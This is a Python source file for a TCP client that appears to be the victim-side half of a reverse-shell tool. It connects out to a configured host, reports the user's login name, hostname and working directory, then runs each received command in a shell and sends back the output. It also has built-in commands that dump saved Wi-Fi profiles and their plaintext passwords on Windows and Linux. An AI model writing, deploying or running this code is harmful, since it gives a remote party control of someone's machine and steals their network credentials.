from .TCPParent import *
from .Constants import *
import socket
import subprocess
from typing import Literal
import json
import sys
import os
import platform
from colorama import Fore, init

init(autoreset=True)


__all__ = ["TCPClient"]


class TCPClient(TCPParent):
    def __init__(self, IP: str, PORT: int) -> None:
        super().__init__(IP, PORT)
        self.__IP = IP
        self.__PORT = int(PORT)
        self.__socket: socket.socket = self.__getVars("__socket")

    def listen(self) -> None:
        try:
            self.__socket.connect((self.__IP, self.__PORT))
            current_dir = os.getcwd()
            username = os.getlogin()
            hostname = socket.gethostname()

            json_data = json.dumps(
                {"pwd": current_dir, "username": username, "hostname": hostname}
            )

            self.__socket.send(f"x-t{json_data}".encode())
            sys.stdout.write(
                generalPrint(
                    "*",
                    "Connection Successful",
                    f"""    {self.__IP}:{self.__PORT}\n    http://{self.__IP}:{self.__PORT}""",
                )
            )

            self.__handleCommand()
        except ConnectionRefusedError:
            self.__printErrorAndExit(
                f"Cannot connect to the Host '{self.__IP}:{self.__PORT}'. Host Refused to Connect",
                "ConnectionRefusedError",
            )
        except ConnectionAbortedError:
            self.__printErrorAndExit(
                f"Cannot connect to the IP '{self.__IP}:{self.__PORT}'. Connection Aborted",
                "ConnectionAbortedError",
            )
        except ConnectionResetError:
            self.__printErrorAndExit(
                f"Cannot connect to the IP '{self.__IP}:{self.__PORT}'. Connection Reset",
                "ConnectionResetError",
            )
        except ConnectionError:
            self.__printErrorAndExit(
                f"Cannot connect to the IP '{self.__IP}:{self.__PORT}'",
                "ConnectionError",
            )
        except Exception as e:
            self.__printErrorAndExit(f"{e}", "Unhandled Error")

    def __handleCommand(self):
        while True:
            response = self.read(self.__socket)
            if response:
                if (
                    response.strip().lower() in CUSTOM_ALIASES
                    or response.strip().lower().split(" ")[0] in CUSTOM_ALIASES
                ):
                    if response.strip() in ["cd", "pwd"]:
                        self.send(os.getcwd())
                    elif response.strip().startswith("cd "):
                        print(99)
                        path = response.removeprefix("cd ").strip()
                        try:
                            os.chdir(path)
                            self.send(os.getcwd())
                        except Exception as e:
                            self.send(f"{e}", "error")
                    continue

                if response.strip().startswith("!"):
                    response = response.lstrip().removeprefix("!")

                if response.lower().strip() in CLIENT_INTERNAL_COMMAND:
                    self.__handleInternalCommand(response)
                    continue
                self.styled_print(
                    f"{Fore.CYAN}{response}", "Command Received ->", "okay", 1
                )
                self.__handleExternalCommand(response)

    def __handleInternalCommand(self, response: str):
        if response.lower() == "exit":
            self.send("x-exited")
            self.close()
            print(self.endingStatement)
            sys.exit(0)

        if response.lower() == "clean":
            self.terminalClean("clean")
            self.send()

    def __handleExternalCommand(self, response: str):
        isWindows = platform.system() == 'Windows'
        if response.strip() == 'List-WiFi':
            if isWindows:
                response = 'netsh wlan show profile'
            else:
                response = 'nmcli connection show'
        elif response.strip().startswith("Get-WiFi"):
            ssid = response.removeprefix("Get-WiFi ")
            if isWindows:
                response = f'netsh wlan show profile {ssid} key=clear'
            else:
                response = f'nmcli --show-secrets connection show {ssid} | grep 802-11-wireless-security.psk:'
        process = subprocess.Popen(
            response,
            shell=True,
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
        )
        output, error = process.communicate()
        process.stdin.close()
        process.stdout.close()
        process.stderr.close()
        if output != b"":
            self.send(output.decode())
        elif error != b"":
            self.send(error.decode(), "error")
        else:
            self.send()

    def close(self) -> None:
        try:
            self.__socket.close()
        except OSError:
            ...

    def send(
        self,
        message: str = "",
        status: Literal["success", "error"] = "success",
        printSuccess: bool = False,
    ) -> bool:
        color = Fore.LIGHTRED_EX if status == "error" else ""
        mod = MOD_IDENTIFIER.get(status, "")
        message = mod + color + message
        status = super().send(self.__socket, message, printSuccess)
        if status:
            self.styled_print(
                f"{Fore.CYAN}\n{message.removeprefix(mod)}", "Response Sent", "okay", 1
            )
            return True
        self.styled_print(
            f"{Fore.CYAN}Failed to send response back.",
            "Response Failed ->",
            "error",
            1,
        )
        return False

    def __getVars(self, var_name: str, parentID: str = "_TCPParent") -> str:
        return getattr(self, f"{parentID}{var_name}")

    def __printErrorAndExit(self, message: str, heading: str | None = None) -> None:
        self.styled_print(message, heading, "error")
        self.__socket.close()
        sys.exit(1)
